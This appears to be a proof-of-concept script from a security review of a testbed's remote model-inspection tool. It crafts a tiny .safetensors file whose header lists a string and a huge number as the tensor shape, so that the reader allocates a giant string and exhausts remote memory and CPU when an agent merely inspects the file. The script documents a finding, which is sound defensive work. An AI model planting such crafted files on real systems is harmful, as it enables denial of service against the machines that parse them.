"""R2-09: inspect_remote_model on a planted .safetensors whose header gives a shape of strings and a large number
makes the reader (on the remote machine) build a huge string ('x' * N) before failing: memory and CPU on the
remote machine for up to the remote time limit, from a 100-byte file the agent merely inspects.
Run: cd <repo> && .venv/bin/python $W/round2/scratch/r2_safetensors_shape_strings.py"""
import io, json, struct, sys, time, tracemalloc
sys.path.insert(0, ".")
from testbed import remote_read

N = 400_000_000  # 400 MB here; 10**10 asks for 10 GB
header = json.dumps({"w": {"dtype": "F32", "shape": ["x", N], "data_offsets": [0, 0]}}).encode()
data = struct.pack("<Q", len(header)) + header
tracemalloc.start()
t = time.time()
try:
    print("result:", remote_read._safetensors(io.BytesIO(data[8:]) if False else io.BytesIO(data), len(data) + 10))
except BaseException as e:
    print("raised:", type(e).__name__)
print(f"file size {len(data)} bytes; peak memory {tracemalloc.get_traced_memory()[1] / 1e6:.0f} MB; {time.time() - t:.2f} s")
